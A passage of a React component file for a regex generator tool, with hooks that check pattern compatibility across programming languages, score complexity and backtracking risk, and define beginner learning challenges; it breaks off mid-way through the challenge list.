import React, { useState, useEffect, useCallback } from 'react';
import './RegexGenerator.css';

// Custom hook for regex syntax compatibility
const useRegexSyntaxCompatibility = () => {
  const [compatibility, setCompatibility] = useState({
    javascript: { supported: true, issues: [], adjustedPattern: '' },
    python: { supported: true, issues: [], adjustedPattern: '' },
    java: { supported: true, issues: [], adjustedPattern: '' },
    csharp: { supported: true, issues: [], adjustedPattern: '' },
    php: { supported: true, issues: [], adjustedPattern: '' },
    go: { supported: true, issues: [], adjustedPattern: '' },
    rust: { supported: true, issues: [], adjustedPattern: '' }
  });

  // Helper functions
  const hasVariableLengthPattern = (pattern) => {
    const variableLengthRegex = /[*+?]|\{\d*,?\d*\}/;
    return variableLengthRegex.test(pattern);
  };

  const hasNestedQuantifiers = (pattern) => {
    return (pattern.match(/\.[*+?]/g) || []).length > 2;
  };

  const suggestPythonLookbehindAlternative = (pattern, fullMatch, content, type) => {
    if (type === '=') {
      return pattern.replace(fullMatch, `(${content})`);
    } else {
      return pattern.replace(fullMatch, '');
    }
  };

  const suggestJavaLookbehindAlternative = (pattern, fullMatch, content, type) => {
    return suggestPythonLookbehindAlternative(pattern, fullMatch, content, type);
  };

  const suggestGoLookbehindAlternative = (pattern) => {
    return pattern.replace(/\(\?<[=!](.*?)\)/g, '');
  };

  const suggestRustLookbehindAlternative = (pattern) => {
    return pattern.replace(/\(\?<=(.*?)\)/g, '(').replace(/\(\?<!(.*?)\)/g, '');
  };

  // JavaScript compatibility analysis
  const analyzeJavaScriptCompatibility = (pattern, flags) => {
    const issues = [];
    let adjustedPattern = pattern;

    const lookbehindRegex = /\(\?<([=!])(.*?)\)/g;
    let lookbehindMatch;
    while ((lookbehindMatch = lookbehindRegex.exec(pattern)) !== null) {
      const [fullMatch, type, content] = lookbehindMatch;
      if (hasVariableLengthPattern(content)) {
        issues.push({
          type: 'warning',
          message: `Variable-length lookbehind may not be supported in all JavaScript engines`,
          severity: 'medium',
          suggestion: 'Consider using fixed-length patterns or alternative approaches'
        });
      }
    }

    if (hasNestedQuantifiers(pattern)) {
      issues.push({
        type: 'performance',
        message: 'Complex nested quantifiers may cause performance issues',
        severity: 'low',
        suggestion: 'Consider simplifying the pattern or using more specific character classes'
      });
    }

    const unicodePropertyRegex = /\\p\{[^}]+\}/g;
    if (unicodePropertyRegex.test(pattern)) {
      issues.push({
        type: 'compatibility',
        message: 'Unicode property escapes require ES2018+',
        severity: 'medium',
        suggestion: 'Ensure target environment supports ES2018+ or use alternative patterns'
      });
    }

    const namedGroupRegex = /\(\?<([^>]+)>/g;
    if (namedGroupRegex.test(pattern)) {
      issues.push({
        type: 'compatibility',
        message: 'Named capture groups require ES2018+',
        severity: 'medium',
        suggestion: 'Ensure target environment supports ES2018+ or use numbered groups'
      });
    }

    return {
      supported: issues.every(issue => issue.severity !== 'high'),
      issues,
      adjustedPattern
    };
  };

  // Python compatibility analysis
  const analyzePythonCompatibility = (pattern, flags) => {
    const issues = [];
    let adjustedPattern = pattern;
    const adjustments = [];

    const lookbehindRegex = /\(\?<([=!])(.*?)\)/g;
    let lookbehindMatch;
    while ((lookbehindMatch = lookbehindRegex.exec(pattern)) !== null) {
      const [fullMatch, type, content] = lookbehindMatch;
      if (hasVariableLengthPattern(content)) {
        issues.push({
          type: 'error',
          message: 'Python does not support variable-length lookbehinds',
          severity: 'high',
          suggestion: 'Use fixed-length lookbehinds or alternative patterns'
        });
        
        adjustedPattern = suggestPythonLookbehindAlternative(adjustedPattern, fullMatch, content, type);
        adjustments.push(`Converted variable-length lookbehind to alternative pattern`);
      }
    }

    const unicodePropertyRegex = /\\p\{([^}]+)\}/g;
    if (unicodePropertyRegex.test(pattern)) {
      issues.push({
        type: 'info',
        message: 'Python uses different syntax for Unicode properties',
        severity: 'low',
        suggestion: 'Use Python\'s native Unicode character classes or the regex library'
      });
      adjustedPattern = adjustedPattern.replace(unicodePropertyRegex, '');
      adjustments.push('Removed Unicode property escapes (requires manual adjustment for Python)');
    }

    if (pattern.includes('(?(condition)yes|no)')) {
      issues.push({
        type: 'warning',
        message: 'Conditional patterns require the regex library, not the standard re module',
        severity: 'medium',
        suggestion: 'Use the regex library instead of re for advanced features'
      });
    }

    return {
      supported: issues.every(issue => issue.severity !== 'high'),
      issues,
      adjustedPattern,
      adjustments
    };
  };

  // Java compatibility analysis
  const analyzeJavaCompatibility = (pattern, flags) => {
    const issues = [];
    let adjustedPattern = pattern;
    const adjustments = [];
    
    const lookbehindRegex = /\(\?<([=!])(.*?)\)/g;
    let lookbehindMatch;
    while ((lookbehindMatch = lookbehindRegex.exec(pattern)) !== null) {
      const [fullMatch, type, content] = lookbehindMatch;
      if (hasVariableLengthPattern(content)) {
        issues.push({
          type: 'error',
          message: 'Java does not support variable-length lookbehinds',
          severity: 'high',
          suggestion: 'Use fixed-length lookbehinds or alternative patterns'
        });
        
        adjustedPattern = suggestJavaLookbehindAlternative(adjustedPattern, fullMatch, content, type);
        adjustments.push(`Converted variable-length lookbehind to alternative pattern`);
      }
    }

    if (pattern.includes('++') || pattern.includes('?+') || pattern.includes('*+')) {
      issues.push({
        type: 'info',
        message: 'Possessive quantifiers are supported in Java',
        severity: 'low',
        suggestion: 'No adjustment needed for Java'
      });
    }

    const unicodePropertyRegex = /\\p\{([^}]+)\}/g;
    if (unicodePropertyRegex.test(pattern)) {
      issues.push({
        type: 'info',
        message: 'Java supports Unicode properties but may use different property names',
        severity: 'low',
        suggestion: 'Verify Unicode property names for Java'
      });
    }

    adjustedPattern = adjustedPattern.replace(/\\/g, '\\\\').replace(/"/g, '\\"');

    return {
      supported: issues.every(issue => issue.severity !== 'high'),
      issues,
      adjustedPattern,
      adjustments
    };
  };

  // C# compatibility analysis
  const analyzeCSharpCompatibility = (pattern, flags) => {
    const issues = [];
    let adjustedPattern = pattern;

    const lookbehindRegex = /\(\?<([=!])(.*?)\)/g;
    let lookbehindMatch;
    while ((lookbehindMatch = lookbehindRegex.exec(pattern)) !== null) {
      const [fullMatch, type, content] = lookbehindMatch;
      if (hasVariableLengthPattern(content)) {
        issues.push({
          type: 'info',
          message: 'C# supports variable-length lookbehinds',
          severity: 'low',
          suggestion: 'No adjustment needed for C#'
        });
      }
    }

    if (pattern.includes('(?<name>') && pattern.includes('(?<-name>')) {
      issues.push({
        type: 'info',
        message: 'Balancing groups are a C# specific feature',
        severity: 'low',
        suggestion: 'This pattern uses C# specific features'
      });
    }

    adjustedPattern = adjustedPattern.replace(/"/g, '""');

    return {
      supported: true,
      issues,
      adjustedPattern
    };
  };

  // PHP compatibility analysis
  const analyzePHPCompatibility = (pattern, flags) => {
    const issues = [];
    let adjustedPattern = pattern;

    const lookbehindRegex = /\(\?<([=!])(.*?)\)/g;
    let lookbehindMatch;
    while ((lookbehindMatch = lookbehindRegex.exec(pattern)) !== null) {
      const [fullMatch, type, content] = lookbehindMatch;
      if (hasVariableLengthPattern(content)) {
        issues.push({
          type: 'warning',
          message: 'PHP PCRE supports variable-length lookbehinds but may have limitations',
          severity: 'medium',
          suggestion: 'Test thoroughly with your PHP version'
        });
      }
    }

    if (pattern.includes('(*')) {
      issues.push({
        type: 'info',
        message: 'PCRE-specific features detected',
        severity: 'low',
        suggestion: 'These are PHP/PCRE specific features'
      });
    }

    return {
      supported: true,
      issues,
      adjustedPattern
    };
  };

  // Go compatibility analysis
  const analyzeGoCompatibility = (pattern, flags) => {
    const issues = [];
    let adjustedPattern = pattern;
    const unsupportedFeatures = [];

    const lookbehindRegex = /\(\?<([=!])(.*?)\)/g;
    if (lookbehindRegex.test(pattern)) {
      issues.push({
        type: 'error',
        message: 'Go does not support lookbehind assertions',
        severity: 'high',
        suggestion: 'Remove lookbehinds or use alternative patterns'
      });
      unsupportedFeatures.push('lookbehinds');
      
      adjustedPattern = suggestGoLookbehindAlternative(pattern);
    }

    const backrefRegex = /\\[1-9]/g;
    if (backrefRegex.test(pattern)) {
      issues.push({
        type: 'warning',
        message: 'Go has limited support for backreferences',
        severity: 'medium',
        suggestion: 'Avoid complex backreferences in Go'
      });
    }

    const namedGroupRegex = /\(\?<([^>]+)>/g;
    if (namedGroupRegex.test(pattern)) {
      issues.push({
        type: 'error',
        message: 'Go does not support named capture groups',
        severity: 'high',
        suggestion: 'Use numbered groups instead'
      });
      adjustedPattern = adjustedPattern.replace(namedGroupRegex, '(');
    }

    if (pattern.includes('++') || pattern.includes('?+') || pattern.includes('*+')) {
      issues.push({
        type: 'error',
        message: 'Go does not support possessive quantifiers',
        severity: 'high',
        suggestion: 'Use greedy quantifiers instead'
      });
      adjustedPattern = adjustedPattern.replace(/\+\+/g, '+').replace(/\?\+/g, '?').replace(/\*\+/g, '*');
    }

    return {
      supported: issues.every(issue => issue.severity !== 'high'),
      issues,
      adjustedPattern,
      unsupportedFeatures
    };
  };

  // Rust compatibility analysis
  const analyzeRustCompatibility = (pattern, flags) => {
    const issues = [];
    let adjustedPattern = pattern;

    const lookbehindRegex = /\(\?<([=!])(.*?)\)/g;
    if (lookbehindRegex.test(pattern)) {
      issues.push({
        type: 'error',
        message: 'Rust does not support lookbehind assertions',
        severity: 'high',
        suggestion: 'Remove lookbehinds or use alternative patterns'
      });
      
      adjustedPattern = suggestRustLookbehindAlternative(pattern);
    }

    const unicodePropertyRegex = /\\p\{([^}]+)\}/g;
    if (unicodePropertyRegex.test(pattern)) {
      issues.push({
        type: 'info',
        message: 'Rust supports Unicode categories but with different syntax',
        severity: 'low',
        suggestion: 'Use Rust\'s Unicode category syntax (e.g., \\\\p{Letter})'
      });
    }

    adjustedPattern = adjustedPattern.replace(/"/g, '\\"');

    return {
      supported: issues.every(issue => issue.severity !== 'high'),
      issues,
      adjustedPattern
    };
  };

  // Main analysis function
  const analyzeCompatibility = useCallback((pattern, flags) => {
    if (!pattern) {
      setCompatibility({
        javascript: { supported: true, issues: [], adjustedPattern: pattern },
        python: { supported: true, issues: [], adjustedPattern: pattern },
        java: { supported: true, issues: [], adjustedPattern: pattern },
        csharp: { supported: true, issues: [], adjustedPattern: pattern },
        php: { supported: true, issues: [], adjustedPattern: pattern },
        go: { supported: true, issues: [], adjustedPattern: pattern },
        rust: { supported: true, issues: [], adjustedPattern: pattern }
      });
      return;
    }

    const newCompatibility = {
      javascript: analyzeJavaScriptCompatibility(pattern, flags),
      python: analyzePythonCompatibility(pattern, flags),
      java: analyzeJavaCompatibility(pattern, flags),
      csharp: analyzeCSharpCompatibility(pattern, flags),
      php: analyzePHPCompatibility(pattern, flags),
      go: analyzeGoCompatibility(pattern, flags),
      rust: analyzeRustCompatibility(pattern, flags)
    };

    setCompatibility(newCompatibility);
  }, []);

  return {
    compatibility,
    analyzeCompatibility
  };
};

// Syntax Compatibility Display Component
const SyntaxCompatibilityDisplay = ({ compatibility, pattern }) => {
  const [expandedLanguage, setExpandedLanguage] = useState(null);

  const getSeverityColor = (severity) => {
    switch (severity) {
      case 'high': return '#ff4444';
      case 'medium': return '#ffaa00';
      case 'low': return '#00aa00';
      default: return '#666666';
    }
  };

  const getIssueIcon = (type) => {
    switch (type) {
      case 'error': return '❌';
      case 'warning': return '⚠️';
      case 'info': return 'ℹ️';
      case 'performance': return '⚡';
      default: return '💡';
    }
  };

  return (
    <div className="compatibility-section">
      <div className="compatibility-header">
        <h3>🔧 Syntax Compatibility</h3>
        <span className="compatibility-subtitle">
          Auto-adjusted for language differences
        </span>
      </div>

      <div className="compatibility-grid">
        {Object.entries(compatibility).map(([language, info]) => (
          <div 
            key={language} 
            className={`compatibility-card ${!info.supported ? 'unsupported' : ''} ${expandedLanguage === language ? 'expanded' : ''}`}
            onClick={() => setExpandedLanguage(expandedLanguage === language ? null : language)}
          >
            <div className="compatibility-card-header">
              <div className="language-info">
                <span className="language-name">
                  {language.charAt(0).toUpperCase() + language.slice(1)}
                </span>
                <span className={`support-status ${info.supported ? 'supported' : 'unsupported'}`}>
                  {info.supported ? '✅ Supported' : '❌ Limited'}
                </span>
              </div>
              <div className="issue-count">
                {info.issues.length > 0 && (
                  <span className={`issue-badge ${info.issues.some(i => i.severity === 'high') ? 'high' : info.issues.some(i => i.severity === 'medium') ? 'medium' : 'low'}`}>
                    {info.issues.length} issue{info.issues.length !== 1 ? 's' : ''}
                  </span>
                )}
                <span className="expand-icon">
                  {expandedLanguage === language ? '▲' : '▼'}
                </span>
              </div>
            </div>

            {expandedLanguage === language && (
              <div className="compatibility-details">
                {info.issues.length === 0 ? (
                  <div className="no-issues">
                    <span className="success-icon">✅</span>
                    <span>No compatibility issues detected</span>
                  </div>
                ) : (
                  <div className="issues-list">
                    {info.issues.map((issue, index) => (
                      <div key={index} className="issue-item">
                        <div className="issue-header">
                          <span className="issue-icon">
                            {getIssueIcon(issue.type)}
                          </span>
                          <span 
                            className="issue-severity"
                            style={{ color: getSeverityColor(issue.severity) }}
                          >
                            {issue.severity.toUpperCase()}
                          </span>
                          <span className="issue-type">{issue.type}</span>
                        </div>
                        <div className="issue-message">{issue.message}</div>
                        <div className="issue-suggestion">
                          <strong>Suggestion:</strong> {issue.suggestion}
                        </div>
                      </div>
                    ))}
                  </div>
                )}

                {info.adjustedPattern && info.adjustedPattern !== pattern && (
                  <div className="pattern-adjustment">
                    <div className="adjustment-header">
                      <span className="adjustment-icon">🔧</span>
                      <span>Auto-adjusted pattern:</span>
                    </div>
                    <code className="adjusted-pattern">
                      {info.adjustedPattern}
                    </code>
                    <div className="adjustment-note">
                      Original pattern was modified for {language} compatibility
                    </div>
                  </div>
                )}

                {info.adjustments && info.adjustments.length > 0 && (
                  <div className="adjustments-list">
                    <div className="adjustments-header">
                      <span>Applied adjustments:</span>
                    </div>
                    <ul className="adjustments">
                      {info.adjustments.map((adjustment, idx) => (
                        <li key={idx}>• {adjustment}</li>
                      ))}
                    </ul>
                  </div>
                )}
              </div>
            )}
          </div>
        ))}
      </div>

      <div className="compatibility-summary">
        <h4>Compatibility Summary</h4>
        <div className="summary-stats">
          <span className="stat supported">
            ✅ Fully supported: {Object.values(compatibility).filter(c => c.supported && c.issues.length === 0).length}
          </span>
          <span className="stat warnings">
            ⚠️ With warnings: {Object.values(compatibility).filter(c => c.supported && c.issues.length > 0).length}
          </span>
          <span className="stat unsupported">
            ❌ Limited support: {Object.values(compatibility).filter(c => !c.supported).length}
          </span>
        </div>
      </div>
    </div>
  );
};

// Match Statistics Hook
const useMatchStatistics = () => {
  const calculateStatistics = useCallback((matches, testText, pattern, executionTime = 0) => {
    if (!matches || matches.length === 0) {
      return {
        totalMatches: 0,
        uniqueMatches: 0,
        averageMatchLength: 0,
        matchLengthDistribution: {},
        executionTime,
        matchPositions: [],
        groupStats: {},
        performance: {
          matchesPerSecond: 0,
          memoryUsage: 0,
          complexity: 'Low'
        }
      };
    }

    // Basic match statistics
    const totalMatches = matches.length;
    const uniqueMatches = new Set(matches.map(m => m.match)).size;
    const totalMatchLength = matches.reduce((sum, match) => sum + match.length, 0);
    const averageMatchLength = totalMatchLength / totalMatches;

    // Match length distribution
    const lengthDistribution = {};
    matches.forEach(match => {
      const length = match.length;
      lengthDistribution[length] = (lengthDistribution[length] || 0) + 1;
    });

    // Match positions and density
    const matchPositions = matches.map(match => ({
      start: match.index,
      end: match.index + match.length,
      length: match.length,
      content: match.match
    }));

    // Group statistics (if any)
    const groupStats = {};
    matches.forEach((match, index) => {
      if (match.groups && match.groups.length > 0) {
        match.groups.forEach((group, groupIndex) => {
          if (group) {
            const groupKey = `group_${groupIndex + 1}`;
            if (!groupStats[groupKey]) {
              groupStats[groupKey] = {
                count: 0,
                totalLength: 0,
                uniqueValues: new Set()
              };
            }
            groupStats[groupKey].count++;
            groupStats[groupKey].totalLength += group.length;
            groupStats[groupKey].uniqueValues.add(group);
          }
        });
      }
    });

    // Calculate group statistics
    Object.keys(groupStats).forEach(key => {
      const group = groupStats[key];
      group.averageLength = group.totalLength / group.count;
      group.uniqueCount = group.uniqueValues.size;
      delete group.uniqueValues; // Clean up for state
    });

    // Performance metrics
    const matchesPerSecond = executionTime > 0 ? (totalMatches / executionTime) * 1000 : 0;
    
    // Estimate memory usage (rough calculation)
    const memoryUsage = matches.reduce((total, match) => total + match.match.length, 0);
    
    // Pattern complexity estimation
    const complexity = estimatePatternComplexity(pattern);

    return {
      totalMatches,
      uniqueMatches,
      averageMatchLength,
      matchLengthDistribution: lengthDistribution,
      executionTime,
      matchPositions,
      groupStats,
      performance: {
        matchesPerSecond,
        memoryUsage,
        complexity
      }
    };
  }, []);

  const estimatePatternComplexity = (pattern) => {
    if (!pattern) return 'Low';
    
    let score = 0;
    
    // Quantifiers
    score += (pattern.match(/[*+?]/g) || []).length * 1;
    score += (pattern.match(/\{[^}]+\}/g) || []).length * 2;
    
    // Groups and alternation
    score += (pattern.match(/\([^)]*\)/g) || []).length * 2;
    score += (pattern.match(/\|/g) || []).length * 3;
    
    // Lookarounds and advanced features
    score += (pattern.match(/\(\?</g) || []).length * 4;
    score += (pattern.match(/\\[dDwWsSbB]/g) || []).length * 1;
    
    // Character classes
    score += (pattern.match(/\[[^\]]*\]/g) || []).length * 2;
    
    if (score < 5) return 'Low';
    if (score < 15) return 'Medium';
    if (score < 30) return 'High';
    return 'Very High';
  };

  const calculateRealTimeStats = useCallback((matches, previousStats) => {
    const currentTime = Date.now();
    const currentMatchCount = matches.length;
    
    const newMatchHistory = [
      ...previousStats.matchHistory.slice(-99), // Keep last 100 entries
      {
        timestamp: currentTime,
        matchCount: currentMatchCount
      }
    ];

    // Calculate current rate (matches per second)
    let currentRate = 0;
    if (newMatchHistory.length > 1) {
      const recentEntry = newMatchHistory[newMatchHistory.length - 1];
      const previousEntry = newMatchHistory[newMatchHistory.length - 2];
      const timeDiff = (recentEntry.timestamp - previousEntry.timestamp) / 1000;
      if (timeDiff > 0) {
        currentRate = (recentEntry.matchCount - previousEntry.matchCount) / timeDiff;
      }
    }

    return {
      matchHistory: newMatchHistory,
      peakMatches: Math.max(previousStats.peakMatches, currentMatchCount),
      currentRate: Math.max(0, currentRate)
    };
  }, []);

  return {
    calculateStatistics,
    calculateRealTimeStats,
    estimatePatternComplexity
  };
};

// Pattern Complexity Analyzer Hook
const usePatternComplexityAnalyzer = () => {
  const analyzePattern = useCallback((pattern) => {
    if (!pattern || pattern.length === 0) {
      return {
        overallScore: 0,
        complexityLevel: 'Low',
        performanceRisk: 'Low',
        readabilityScore: 100,
        optimizationSuggestions: [],
        patternBreakdown: {
          quantifiers: 0,
          groups: 0,
          alternations: 0,
          lookarounds: 0,
          characterClasses: 0,
          anchors: 0,
          escapes: 0
        },
        performanceMetrics: {
          worstCaseComplexity: 'O(n)',
          backtrackingRisk: 'Low',
          memoryUsage: 'Low'
        },
        patternStructure: {
          nestingDepth: 0,
          longestAlternation: 0,
          quantifierChains: 0
        }
      };
    }

    // Pattern breakdown analysis
    const patternBreakdown = analyzePatternBreakdown(pattern);
    
    // Structural analysis
    const patternStructure = analyzePatternStructure(pattern);
    
    // Calculate complexity scores
    const complexityScores = calculateComplexityScores(patternBreakdown, patternStructure);
    
    // Performance risk assessment
    const performanceMetrics = assessPerformanceRisk(patternBreakdown, patternStructure);
    
    // Readability score
    const readabilityScore = calculateReadabilityScore(pattern, patternBreakdown);
    
    // Optimization suggestions
    const optimizationSuggestions = generateOptimizationSuggestions(patternBreakdown, patternStructure, complexityScores.overallScore);

    return {
      overallScore: complexityScores.overallScore,
      complexityLevel: complexityScores.complexityLevel,
      performanceRisk: performanceMetrics.performanceRisk,
      readabilityScore,
      optimizationSuggestions,
      patternBreakdown,
      performanceMetrics,
      patternStructure
    };
  }, []);

  const analyzePatternBreakdown = (pattern) => {
    const breakdown = {
      quantifiers: 0,
      groups: 0,
      alternations: 0,
      lookarounds: 0,
      characterClasses: 0,
      anchors: 0,
      escapes: 0
    };

    // Quantifiers: *, +, ?, {n}, {n,}, {n,m}
    breakdown.quantifiers = (pattern.match(/[*+?]|\{\d*,?\d*\}/g) || []).length;

    // Groups: (), (?:), (?=), (?!), (?<=), (?<!), (?>)
    breakdown.groups = (pattern.match(/\((?:\?[:=!<>\-]?)?/g) || []).length;

    // Alternations: |
    breakdown.alternations = (pattern.match(/\|/g) || []).length;

    // Lookarounds: (?=), (?!), (?<=), (?!)
    breakdown.lookarounds = (pattern.match(/\(\?[=!<]/g) || []).length;

    // Character classes: [], [^]
    breakdown.characterClasses = (pattern.match(/\[[^\]]*\]/g) || []).length;

    // Anchors: ^, $
    breakdown.anchors = (pattern.match(/[\^$]/g) || []).length;

    // Escape sequences: \d, \w, \s, etc.
    breakdown.escapes = (pattern.match(/\\[dDwWsSbB0-9]/g) || []).length;

    return breakdown;
  };

  const analyzePatternStructure = (pattern) => {
    let nestingDepth = 0;
    let maxNestingDepth = 0;
    let currentAlternationLength = 0;
    let longestAlternation = 0;
    let quantifierChains = 0;
    let currentQuantifierChain = 0;

    // Analyze nesting and structure
    for (let i = 0; i < pattern.length; i++) {
      const char = pattern[i];
      
      if (char === '(') {
        nestingDepth++;
        maxNestingDepth = Math.max(maxNestingDepth, nestingDepth);
        
        // Check for non-capturing groups
        if (pattern[i + 1] === '?') {
          i++; // Skip the '?' character
        }
      } else if (char === ')') {
        nestingDepth--;
      } else if (char === '|') {
        currentAlternationLength++;
        longestAlternation = Math.max(longestAlternation, currentAlternationLength);
      } else if (char === '[') {
        // Skip character class
        const endIndex = pattern.indexOf(']', i);
        if (endIndex !== -1) i = endIndex;
      } else if (char === '\\') {
        i++; // Skip escaped character
      }

      // Track quantifier chains
      if ('*+?{'.includes(char)) {
        currentQuantifierChain++;
      } else if (currentQuantifierChain > 0 && !'*+?{'.includes(char)) {
        if (currentQuantifierChain > 1) {
          quantifierChains++;
        }
        currentQuantifierChain = 0;
      }
    }

    // Check for quantifiers at the end
    if (currentQuantifierChain > 1) {
      quantifierChains++;
    }

    return {
      nestingDepth: maxNestingDepth,
      longestAlternation: longestAlternation + 1, // Add 1 for the base case
      quantifierChains
    };
  };

  const calculateComplexityScores = (breakdown, structure) => {
    let score = 0;

    // Weighted scoring system
    const weights = {
      quantifiers: 2,
      groups: 3,
      alternations: 4,
      lookarounds: 5,
      characterClasses: 2,
      anchors: 1,
      escapes: 1,
      nestingDepth: 10,
      longestAlternation: 5,
      quantifierChains: 8
    };

    // Calculate base score from pattern breakdown
    score += breakdown.quantifiers * weights.quantifiers;
    score += breakdown.groups * weights.groups;
    score += breakdown.alternations * weights.alternations;
    score += breakdown.lookarounds * weights.lookarounds;
    score += breakdown.characterClasses * weights.characterClasses;
    score += breakdown.anchors * weights.anchors;
    score += breakdown.escapes * weights.escapes;

    // Add structural complexity
    score += structure.nestingDepth * weights.nestingDepth;
    score += structure.longestAlternation * weights.longestAlternation;
    score += structure.quantifierChains * weights.quantifierChains;

    // Normalize score to 0-100
    const normalizedScore = Math.min(100, Math.max(0, score / 2));

    // Determine complexity level
    let complexityLevel = 'Low';
    if (normalizedScore >= 70) complexityLevel = 'Very High';
    else if (normalizedScore >= 50) complexityLevel = 'High';
    else if (normalizedScore >= 25) complexityLevel = 'Medium';

    return {
      overallScore: Math.round(normalizedScore),
      complexityLevel
    };
  };

  const assessPerformanceRisk = (breakdown, structure) => {
    let backtrackingRisk = 'Low';
    let worstCaseComplexity = 'O(n)';
    let memoryUsage = 'Low';

    // Assess backtracking risk
    const backtrackingScore = 
      (breakdown.quantifiers * 2) + 
      (breakdown.alternations * 3) + 
      (structure.nestingDepth * 5) +
      (structure.quantifierChains * 10);

    if (backtrackingScore > 50) backtrackingRisk = 'Very High';
    else if (backtrackingScore > 30) backtrackingRisk = 'High';
    else if (backtrackingScore > 15) backtrackingRisk = 'Medium';

    // Assess worst-case complexity
    if (breakdown.alternations > 5 || structure.nestingDepth > 3) {
      worstCaseComplexity = 'O(2^n)';
    } else if (breakdown.quantifiers > 10 || breakdown.alternations > 2) {
      worstCaseComplexity = 'O(n^2)';
    }

    // Assess memory usage
    const memoryScore = breakdown.groups * 2 + structure.nestingDepth * 3;
    if (memoryScore > 20) memoryUsage = 'Very High';
    else if (memoryScore > 12) memoryUsage = 'High';
    else if (memoryScore > 6) memoryUsage = 'Medium';

    const performanceRisk = 
      backtrackingRisk === 'Very High' || worstCaseComplexity === 'O(2^n)' ? 'Very High' :
      backtrackingRisk === 'High' || worstCaseComplexity === 'O(n^2)' ? 'High' :
      backtrackingRisk === 'Medium' ? 'Medium' : 'Low';

    return {
      worstCaseComplexity,
      backtrackingRisk,
      memoryUsage,
      performanceRisk
    };
  };

  const calculateReadabilityScore = (pattern, breakdown) => {
    let score = 100;

    // Penalize long patterns
    if (pattern.length > 100) score -= 20;
    else if (pattern.length > 50) score -= 10;

    // Penalize high complexity features
    score -= breakdown.alternations * 3;
    score -= breakdown.lookarounds * 4;
    score -= breakdown.groups * 2;
    score -= breakdown.quantifiers;

    // Bonus for good practices
    if (pattern.includes('(?:)')) score += 5; // Non-capturing groups
    if (!pattern.includes('.*')) score += 10; // Avoid greedy dot-star
    if (pattern.length < 30) score += 10; // Concise patterns

    return Math.max(0, Math.min(100, Math.round(score)));
  };

  const generateOptimizationSuggestions = (breakdown, structure, overallScore) => {
    const suggestions = [];

    // General suggestions based on complexity
    if (overallScore > 70) {
      suggestions.push({
        type: 'critical',
        message: 'Pattern is very complex and may cause performance issues',
        suggestion: 'Consider breaking this into multiple simpler patterns'
      });
    }

    // Quantifier-related suggestions
    if (breakdown.quantifiers > 8) {
      suggestions.push({
        type: 'warning',
        message: 'High number of quantifiers may cause backtracking',
        suggestion: 'Use more specific character classes instead of .*'
      });
    }

    if (structure.quantifierChains > 0) {
      suggestions.push({
        type: 'warning',
        message: 'Nested quantifiers detected (exponential complexity risk)',
        suggestion: 'Avoid patterns like (.*)* or (.+)+'
      });
    }

    // Alternation suggestions
    if (breakdown.alternations > 3) {
      suggestions.push({
        type: 'warning',
        message: 'Multiple alternations can slow down matching',
        suggestion: 'Use character classes [abc] instead of a|b|c when possible'
      });
    }

    if (structure.longestAlternation > 5) {
      suggestions.push({
        type: 'warning',
        message: 'Long alternation chain detected',
        suggestion: 'Consider using a trie structure or preprocessing'
      });
    }

    // Grouping suggestions
    if (breakdown.groups > 5) {
      suggestions.push({
        type: 'info',
        message: 'Many capture groups may impact performance',
        suggestion: 'Use non-capturing groups (?: ) when you don\'t need to capture'
      });
    }

    // Lookaround suggestions
    if (breakdown.lookarounds > 2) {
      suggestions.push({
        type: 'info',
        message: 'Multiple lookarounds can be expensive',
        suggestion: 'Ensure lookarounds are necessary and cannot be replaced with simpler patterns'
      });
    }

    // Character class suggestions
    if (breakdown.characterClasses > 3) {
      suggestions.push({
        type: 'info',
        message: 'Multiple character classes',
        suggestion: 'Combine character classes when possible: [a-z] instead of [abc...xyz]'
      });
    }

    // Nesting suggestions
    if (structure.nestingDepth > 3) {
      suggestions.push({
        type: 'warning',
        message: 'Deep nesting can cause stack issues',
        suggestion: 'Flatten the pattern structure if possible'
      });
    }

    // Performance-specific suggestions
    if (breakdown.quantifiers > 0 && !breakdown.anchors) {
      suggestions.push({
        type: 'info',
        message: 'Quantifiers without anchors may cause unnecessary scanning',
        suggestion: 'Use ^ and $ anchors to limit matching scope'
      });
    }

    // Readability suggestions
    if (breakdown.escapes > 10) {
      suggestions.push({
        type: 'info',
        message: 'Many escape sequences reduce readability',
        suggestion: 'Use character classes for better readability'
      });
    }

    // If no major issues, provide positive feedback
    if (suggestions.length === 0 && overallScore < 30) {
      suggestions.push({
        type: 'success',
        message: 'Pattern is well-optimized and readable',
        suggestion: 'No major optimization needed'
      });
    }

    return suggestions.slice(0, 8); // Limit to 8 suggestions
  };

  const getComplexityColor = (level) => {
    switch (level) {
      case 'Low': return '#00aa00';
      case 'Medium': return '#ffaa00';
      case 'High': return '#ff4444';
      case 'Very High': return '#aa0000';
      default: return '#666666';
    }
  };

  const getRiskColor = (risk) => {
    switch (risk) {
      case 'Low': return '#00aa00';
      case 'Medium': return '#ffaa00';
      case 'High': return '#ff4440';
      case 'Very High': return '#aa0000';
      default: return '#666666';
    }
  };

  return {
    analyzePattern,
    getComplexityColor,
    getRiskColor
  };
};

// Learning Progress Tracker Hook
const useLearningProgressTracker = () => {
  const STORAGE_KEYS = {
    LEARNING_PROGRESS: 'regex-learning-progress',
    PRACTICE_HISTORY: 'regex-practice-history'
  };

  // Learning challenges and milestones
  const learningChallenges = {
    basicSyntax: [
      {
        id: 'basic-1',
        title: 'Literal Characters',
        description: 'Match exact text sequences',
        pattern: 'hello',
        testCases: [
          { text: 'hello world', shouldMatch: true },
          { text: 'Hello world', shouldMatch: false },
          { text: 'hell world', shouldMatch: false }
        ],
        points: 10,
        difficulty: 'beginner'
      },
      {
        id: 'basic-2',
        title: 'Dot Metacharacter',
        description: 'Use . to match any single character',
        pattern: 'h.llo',
        testCases: [
          { text: 'hello', shouldMatch: true },
          { text: 'hallo', shouldMatch: true },
          { text: 'hllo', shouldMatch: false }
        ],
        points: 15,
        difficulty: 'beginner'
      }
    ],
    quantifiers: [
      {
        id: 'quant-1',
        title: 'Asterisk Quantifier',
        description: 'Use * to match 0 or more occurrences',
        pattern: 'a*b',
        testCases: [
          { text: 'b', shouldMatch: true },
          { text: 'ab', shouldMatch: true },
          { text: 'aab', shouldMatch: true },
          { text: 'ac', shouldMatch: false }
        ],
        points: 20,
        difficulty: 'beginner'
      },
      {
        id: 'quant-2',
        title: 'Plus Quantifier',
        description: 'Use + to match 1 or more occurrences',
        pattern: 'a+b',
        testCases: [
          { text: 'ab', shouldMatch: true },
          { text: 'aab', shouldMatch: true },
          { text: 'b', shouldMatch: false }
        ],
        points: 20,
        difficulty: 'beginner'
      }
    ],
    characterClasses: [
      {
        id: 'char-1',
        title: 'Basic Character Class',
        description: 'Use [ ] to match specific characters',
        pattern: '[aeiou]',
